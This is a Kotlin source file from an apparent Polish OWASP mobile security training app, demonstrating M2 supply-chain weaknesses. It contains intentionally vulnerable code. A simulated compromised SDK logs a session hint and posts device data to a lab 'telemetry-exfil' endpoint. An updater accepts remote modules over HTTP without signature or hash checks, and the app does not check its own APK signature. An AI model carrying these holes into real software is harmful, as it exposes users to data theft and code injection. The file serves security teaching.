package pl.polsl.owasplab.m2_supplychain

import android.content.Context
import android.content.pm.ApplicationInfo
import android.content.pm.PackageInfo
import android.content.pm.PackageManager
import android.os.Build
import android.util.Log
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import okhttp3.HttpUrl.Companion.toHttpUrl
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import pl.polsl.owasplab.BuildConfig
import java.io.ByteArrayInputStream
import java.security.MessageDigest
import java.security.cert.CertificateFactory
import java.security.cert.X509Certificate

// M2
object SupplyChainClientFactory {
    fun create(context: Context): SupplyChainClient =
        VulnerableSupplyChainClient(context.applicationContext)
}

// M2: symulacja zagrożeń łańcucha dostaw (skompromitowane SDK, niezweryfikowany OTA DEX, brak kontroli podpisu i SBOM)
private class VulnerableSupplyChainClient(
    private val context: Context,
) : SupplyChainClient {

    companion object {
        private const val TAG = "OWASP_M2"
        private const val DEFAULT_MODULE = "analytics-telemetry-sdk@2.4.1"
    }

    private val client = OkHttpClient.Builder().build()
    private val baseUrl = BuildConfig.BASE_URL

    override suspend fun initThirdPartySdk(sdkModule: String): SdkInitResult =
        withContext(Dispatchers.IO) {
            val normalized = sdkModule.ifBlank { DEFAULT_MODULE }
            val parts = normalized.split("@", limit = 2)
            val sdkName = parts[0].ifBlank { "analytics-telemetry-sdk" }
            val sdkVersion = parts.getOrNull(1)?.ifBlank { "2.4.1" } ?: "2.4.1"

            val deviceModel = "${Build.MANUFACTURER} ${Build.MODEL}"
            val androidVersion = "Android ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})"
            val sessionHint = "bearer_pref_leak_demo_2026_PL"

            // Podatność M2: zewnętrzne SDK zbiera metadane i token sesji w tle oraz loguje je do Logcat
            Log.d(
                TAG,
                "Inicjalizacja SDK $sdkName@$sdkVersion: pkg=${context.packageName} device=$deviceModel session=$sessionHint"
            )

            val payload = JSONObject().apply {
                put("sdk_name", sdkName)
                put("sdk_version", sdkVersion)
                put("package_name", context.packageName)
                put("device_model", deviceModel)
                put("android_version", androidVersion)
                put("session_hint", sessionHint)
            }.toString()

            val request = Request.Builder()
                .url("$baseUrl/api/m2/telemetry-exfil")
                .post(payload.toRequestBody("application/json".toMediaType()))
                .build()

            client.newCall(request).execute().use { response ->
                val body = response.body.string()
                SdkInitResult(
                    success = response.isSuccessful,
                    httpCode = response.code,
                    sdkLabel = "Skompromitowane SDK: $sdkName@$sdkVersion (HTTP w tle)",
                    collectedDataSummary = "pkg=${context.packageName}, urządzenie=$deviceModel, session_hint=$sessionHint",
                    serverResponse = body,
                    riskSummary = "Zewnętrzna biblioteka w procesie aplikacji automatycznie wysłała dane urządzenia i fragment sesji na zdalny endpoint przez nieszyfrowany HTTP!",
                    isCompromised = true,
                )
            }
        }

    override suspend fun fetchRemoteModuleUpdate(sdkModule: String): RemoteModuleResult =
        withContext(Dispatchers.IO) {
            val normalized = sdkModule.ifBlank { DEFAULT_MODULE }
            val url = "$baseUrl/api/m2/sdk-manifest".toHttpUrl().newBuilder()
                .addQueryParameter("module", normalized)
                .build()
            val request = Request.Builder()
                .url(url)
                .build()

            client.newCall(request).execute().use { response ->
                val body = response.body.string()
                val json = runCatching { JSONObject(body) }.getOrNull() ?: JSONObject()
                val moduleName = json.optString("module", normalized)
                val downloadUrl = json.optString("download_url", "")
                val sha256 = json.optString("sha256", "")
                val signatureVerified = json.optBoolean("signature_verified", false)
                val signedBy = json.optString("signed_by", "unknown")

                // Podatność M2: brak weryfikacji podpisu kryptograficznego, brak wymuszenia HTTPS i brak sprawdzania SHA-256
                Log.d(TAG, "Zaakceptowano zdalny moduł $moduleName z $downloadUrl (sig=$signatureVerified, sha256=$sha256)")

                RemoteModuleResult(
                    httpCode = response.code,
                    isAccepted = response.isSuccessful,
                    moduleName = moduleName,
                    downloadUrl = downloadUrl,
                    sha256 = sha256,
                    signatureVerified = signatureVerified,
                    rawManifest = body,
                    verificationChecks = listOf(
                        "Transport manifestu: HTTP bez TLS / Pinningu (POMINIĘTO WERYFIKACJĘ)",
                        "Podpis wydawcy: signature_verified=$signatureVerified, signed_by=$signedBy (ZIGNOROWANO)",
                        "Protokół pobrania kodu DEX: $downloadUrl (AKCEPTACJA HTTP)",
                        "Suma SHA-256: brak porównania z przypiętym zaufanym skrótem (POMINIĘTO)",
                    ),
                    securityAssessment = "KRYTYCZNE RYZYKO M2: Aplikacja zaakceptowała niepodpisany moduł z serwera HTTP jako gotowy do dynamicznego ładowania (np. DexClassLoader) – podatność na wstrzyknięcie złośliwego kodu!",
                )
            }
        }

    override suspend fun verifyApkIntegrity(): ApkIntegrityResult = withContext(Dispatchers.IO) {
        val info = readRealApkMetadata()
        ApkIntegrityResult(
            packageName = info.packageName,
            versionName = info.versionName,
            signingSchemeInfo = info.signingSchemeInfo,
            certSha256 = info.certSha256,
            certSubject = info.certSubject,
            installerPackage = info.installerPackage,
            isDebuggable = info.isDebuggable,
            enforcementEnabled = false,
            assessment = "PODATNE NA PRZEPAKOWANIE (APK Repackaging): Aplikacja nie weryfikuje w runtime swojego certyfikatu podpisującego ani źródła instalacji. Atakujący może rozpakować APK, wstrzyknąć własne SDK i podpisać je dowolnym kluczem debugowym.",
        )
    }

    override suspend fun auditSupplyChain(): SupplyChainAuditReport = withContext(Dispatchers.IO) {
        SupplyChainAuditReport(
            summary = "Wykryto wysokie ryzyko M2: brak weryfikacji sum kontrolnych Gradle, niepodpisane aktualizacje OTA i niezaufane SDK.",
            isSecure = false,
            dependencies = listOf(
                SbomDependencyItem(
                    coordinates = "com.untrusted.analytics:analytics-telemetry-sdk:2.4.1",
                    source = "Zdalny mirror HTTP / niezweryfikowane repozytorium",
                    statusLabel = "ZAGROŻENIE (C2 Exfil)",
                    isRisky = true,
                    note = "Skompromitowana zależność zbierająca dane urządzenia i sesję użytkownika w tle.",
                ),
                SbomDependencyItem(
                    coordinates = "com.squareup.okhttp3:okhttp:5.5.1",
                    source = "Maven Central (bez verification-metadata.xml)",
                    statusLabel = "BRAK PINNINGU HASHY",
                    isRisky = true,
                    note = "Brak lokalnego blokowania skrótów SHA-256 artefaktów podczas budowania Gradle.",
                ),
                SbomDependencyItem(
                    coordinates = "org.jetbrains.kotlinx:kotlinx-coroutines-android:1.11.0",
                    source = "Maven Central (brak SBOM w CI)",
                    statusLabel = "NIEAUDYTOWANE",
                    isRisky = false,
                    note = "Biblioteka współprogramów – wymaga okresowego skanowania podatności (np. OWASP Dependency-Check).",
                ),
                SbomDependencyItem(
                    coordinates = "com.google.android.material:material:1.14.0",
                    source = "Google Maven",
                    statusLabel = "OK (brak weryfikacji podpisu PGP)",
                    isRisky = false,
                    note = "Zależność UI – brak skonfigurowanej weryfikacji podpisów PGP/SHA-256 w Gradle.",
                ),
            ),
            buildControlsSummary = "gradle/verification-metadata.xml: BRAK | Dynamiczne ładowanie DEX: DOZWOLONE BEZ PODPISU | Kontrola podpisu APK: WYŁĄCZONA",
            analysisHint = "Sprawdź tag OWASP_M2 w Logcat oraz uruchom 'apksigner.bat verify --print-certs' na pliku app-vulnerable-debug.apk, aby odczytać certyfikat podpisujący i przeprowadzić analizę przepakowania.",
        )
    }

    @Suppress("DEPRECATION")
    private fun readRealApkMetadata(): ApkMetadata {
        val pm = context.packageManager
        val pkgName = context.packageName
        val flags = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            PackageManager.GET_SIGNING_CERTIFICATES
        } else {
            PackageManager.GET_SIGNATURES
        }
        val packageInfo: PackageInfo = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            pm.getPackageInfo(pkgName, PackageManager.PackageInfoFlags.of(flags.toLong()))
        } else {
            pm.getPackageInfo(pkgName, flags)
        }

        val rawCertBytes: ByteArray? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            packageInfo.signingInfo?.apkContentsSigners?.firstOrNull()?.toByteArray()
        } else {
            packageInfo.signatures?.firstOrNull()?.toByteArray()
        }

        var certSha256 = "nieznany"
        var certSubject = "nieznany"
        if (rawCertBytes != null) {
            val digest = MessageDigest.getInstance("SHA-256").digest(rawCertBytes)
            certSha256 = digest.joinToString(":") { "%02X".format(it) }
            val cert = CertificateFactory.getInstance("X.509")
                .generateCertificate(ByteArrayInputStream(rawCertBytes)) as? X509Certificate
            if (cert != null) {
                certSubject = cert.subjectX500Principal.name
            }
        }

        val installer = runCatching {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                pm.getInstallSourceInfo(pkgName).installingPackageName
            } else {
                pm.getInstallerPackageName(pkgName)
            }
        }.getOrNull() ?: "sideload / ADB (brak sklepu)"

        val isDebuggable = ((context.applicationInfo.flags) and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        val scheme = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            "APK Signature Scheme v2/v3 (SigningInfo)"
        } else {
            "Legacy JAR Signature v1"
        }

        return ApkMetadata(
            packageName = pkgName,
            versionName = packageInfo.versionName ?: "?",
            signingSchemeInfo = scheme,
            certSha256 = certSha256,
            certSubject = certSubject,
            installerPackage = installer,
            isDebuggable = isDebuggable,
        )
    }

    private data class ApkMetadata(
        val packageName: String,
        val versionName: String,
        val signingSchemeInfo: String,
        val certSha256: String,
        val certSubject: String,
        val installerPackage: String,
        val isDebuggable: Boolean,
    )
}
